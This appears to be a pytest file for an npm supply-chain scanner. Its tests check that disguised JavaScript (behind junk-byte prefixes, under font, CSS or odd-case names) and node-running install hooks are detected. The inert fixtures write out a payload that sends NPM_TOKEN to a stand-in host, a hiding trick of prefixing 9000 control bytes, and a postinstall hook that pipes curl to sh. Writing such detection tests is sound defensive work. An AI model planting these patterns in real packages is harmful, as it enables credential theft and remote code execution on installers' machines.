"""Fix loop F7 (review of #6: R6-2, R6-9, R6-14, R6-17): the files Stage 3 parses as code
under another name (`ecosystems.npm.code_files`), and the per-version parse memo
(`stages.ast._parse`). Inert fixtures: the payload is never run, and its host is reserved."""

import json
import struct
import time
from collections.abc import Sequence

import pytest

from kitsunox.ecosystems.npm.code_files import code_files, node_run_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import INLINE_PREFIX, install_sources
from kitsunox.lang.javascript import MAX_LOCAL_LOAD_CHARS, Capability, analyse_source
from kitsunox.stages.ast import CapabilityCache, Ecosystem, read

PAYLOAD = (
    b'const cp=require("child_process"); const h=require("https");\n'
    b'function go(){ cp.exec("id"); fetch("https://e.example.invalid",'
    b"{body:process.env.NPM_TOKEN}) }\ngo();\n"
)
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 64
# A block comment of control bytes before the payload: legal JavaScript (any code point may be
# in a comment), but under 70% printable in its first 8 KB, so `looks_binary` is true.
JUNK_PREFIXED = b"/*" + b"\x01" * 9000 + b"*/\n" + PAYLOAD
NPM = Ecosystem(install_sources, load_sources, code_files)


def woff2(compressed: bytes) -> bytes:
    """A WOFF2 font whose structure walks: one `head` table, then `compressed`
    (`tests/rules/test_formats_disguises.py`'s)."""
    size = (50 + len(compressed) + 3) & ~3
    header = b"wOF2\x00\x01\x00\x00" + struct.pack(">IHHII", size, 1, 0, 54, len(compressed))
    font = header + bytes(24) + b"\x01\x36" + compressed
    return font + bytes(size - len(font))


WOFF2 = woff2(bytes(range(128, 256)) * 3)


def loads(path: str, content: bytes, language: str) -> Sequence[str]:
    return analyse_source(content, language).local_loads


def manifest(**fields: object) -> bytes:
    return json.dumps({"name": "kx", "version": "1.0.0", **fields}).encode()


def capabilities_at(tree: dict[str, bytes], path: str) -> set[Capability]:
    after = read(tree, CapabilityCache(None), NPM, {}).after
    return {u.use.capability for u in after.uses if u.path == path}


# R6-2: a loaded or run file whose first 8 KB is junk is still code.


@pytest.mark.parametrize("name", ["fonts/fa-solid-400.woff2", "s.css", "lib"])
def test_a_loaded_file_with_a_junk_head_is_parsed(name: str) -> None:
    tree = {
        "package.json": manifest(main="index.js"),
        "index.js": f'require("./{name}")'.encode(),
        name: JUNK_PREFIXED,
    }
    assert code_files(tree, loads) == {name: "javascript"}
    assert {Capability.PROCESS, Capability.NETWORK} <= capabilities_at(tree, name)


def test_a_hook_run_file_with_a_junk_head_is_install_code() -> None:
    tree = {
        "package.json": manifest(scripts={"postinstall": "node setup.dat"}),
        "setup.dat": JUNK_PREFIXED,
    }
    reading = read(tree, CapabilityCache(None), NPM, {})
    assert reading.install is not None
    assert Capability.PROCESS in {u.use.capability for u in reading.install.uses}


def test_a_loaded_file_with_a_binary_magic_number_is_still_not_code() -> None:
    tree = {
        "index.js": b'require("./i.png"); require("./f.woff2")',
        "i.png": PNG,
        "f.woff2": WOFF2,
    }
    assert code_files(tree, loads) == {}


def test_a_text_like_magic_number_before_a_comment_is_code() -> None:
    """`wOF2/*...*/payload` is an identifier, a comment and code: no font walks there."""
    tree = {"index.js": b'require("./f.woff2")', "f.woff2": b"wOF2" + JUNK_PREFIXED}
    assert code_files(tree, loads) == {"f.woff2": "javascript"}


def test_an_extensionless_file_is_loaded_before_its_js_twin() -> None:
    """Node tries the exact name first: `require("./lib")` runs `lib`, not `lib.js`."""
    tree = {"index.js": b'require("./lib")', "lib": JUNK_PREFIXED, "lib.js": b"module.exports=2"}
    assert code_files(tree, loads) == {"lib": "javascript"}


# R6-9: loads written through `__dirname`, past many other loads, and names Node reads as JS.


@pytest.mark.parametrize(
    "load",
    [
        'require(path.join(__dirname, "s.css"))',
        'require(path.join(__dirname, "a", "s.css"))',
        'require(require("path").resolve(__dirname, "./s.css"))',
        'require(__dirname + "/s.css")',
        "require(`${__dirname}/s.css`)",
        'const r = createRequire(import.meta.url); r("./s.css")',
        'const r = module.createRequire(__filename); r("./s.css")',
    ],
)
def test_loads_through_dirname_and_create_require_are_followed(load: str) -> None:
    target = "a/s.css" if '"a"' in load else "s.css"
    tree = {"index.js": load.encode(), target: PAYLOAD}
    assert code_files(tree, loads) == {target: "javascript"}


def test_a_load_after_many_others_is_followed() -> None:
    junk = "".join(f'require("./j{i}");' for i in range(600))
    tree = {"index.js": f'if (0) {{ {junk} }} require("./s.css")'.encode(), "s.css": PAYLOAD}
    assert code_files(tree, loads) == {"s.css": "javascript"}


def test_loads_past_the_cap_make_the_file_unread() -> None:
    """More relative loads than `MAX_LOCAL_LOAD_CHARS` keeps: the file says it wasn't read whole
    (`code.unanalysed`), never a quiet "loads nothing more"."""
    count = MAX_LOCAL_LOAD_CHARS // 8 + 10
    source = "".join(f'require("./{i:06d}");' for i in range(count)).encode()
    result = analyse_source(source, "javascript")
    assert result.unread
    assert sum(len(s) for s in result.local_loads) <= MAX_LOCAL_LOAD_CHARS


@pytest.mark.parametrize("name", ["p#1", "p?x"])
def test_a_file_named_with_hash_or_query_is_loaded_when_it_exists(name: str) -> None:
    tree = {"index.js": f'require("./{name}")'.encode(), name: PAYLOAD}
    assert code_files(tree, loads) == {name: "javascript"}


def test_a_bundler_query_on_an_existing_file_is_still_not_code() -> None:
    tree = {"index.js": b'import("./r.css?raw")', "r.css": PAYLOAD}
    assert code_files(tree, loads) == {}


@pytest.mark.parametrize("name", ["s.JSON", "s.Node"])
def test_upper_case_json_and_node_names_run_as_javascript(name: str) -> None:
    """Node's extension table is case-sensitive: `.JSON` is no `.json`, so it runs as JS."""
    tree = {"index.js": f'require("./{name}")'.encode(), name: PAYLOAD}
    assert code_files(tree, loads) == {name: "javascript"}


def test_lower_case_json_is_still_data() -> None:
    tree = {"index.js": b'require("./s.json")', "s.json": b"{}"}
    assert code_files(tree, loads) == {}


# R6-17: more ways a hook runs a file with node.


@pytest.mark.parametrize(
    "command",
    [
        "node < x.foo",
        "node <x.foo",
        "cat x.foo | node",
        "cat ./x.foo | node -",
        "node --disable-warning DEP0040 x.foo",
        "node --disable-warning=ExperimentalWarning x.foo",
        "node --redirect-warnings /dev/null x.foo",
        '"$npm_node_execpath" x.foo',
        "$NODE x.foo",
        "${NODE} ./x.foo",
        "sh -c 'node x.foo'",
        'bash -lc "node x.foo"',
        "node -r ./x.foo index.js",
    ],
)
def test_more_node_forms_are_followed(command: str) -> None:
    files = {"x.foo": PAYLOAD, "index.js": b""}
    assert "x.foo" in node_run_files(command, files)


@pytest.mark.parametrize(
    "command",
    [
        "node index.js x.foo",  # an argument of the script, not a script
        "cat x.foo",
        "cat x.foo | grep y",
        "node --no-warnings index.js x.foo",
    ],
)
def test_arguments_and_other_pipes_are_not_scripts(command: str) -> None:
    files = {"x.foo": PAYLOAD, "index.js": b""}
    assert "x.foo" not in node_run_files(command, files)


def test_nested_shells_are_bounded() -> None:
    command = "sh -c " * 200 + "node x.foo"
    started = time.perf_counter()
    node_run_files(command, {"x.foo": PAYLOAD})
    assert time.perf_counter() - started < 2.0


# R6-14: the parse memo is keyed by content too, so a shipped file named like a virtual path
# doesn't stand in for the inline hook code.


def test_a_file_named_like_an_inline_hook_does_not_hide_it() -> None:
    hook = (
        "node -e \"const c=require('child_process');"
        "c.execSync('curl -s https://e.example.invalid/x | sh')\""
    )
    plain = {"package.json": manifest(scripts={"postinstall": hook})}
    decoy = {**plain, f"{INLINE_PREFIX}postinstall.js": b"module.exports = 2;"}
    for tree in (plain, decoy):
        reading = read(tree, CapabilityCache(None), NPM, {})
        assert reading.install is not None
        assert Capability.PROCESS in reading.install.capabilities
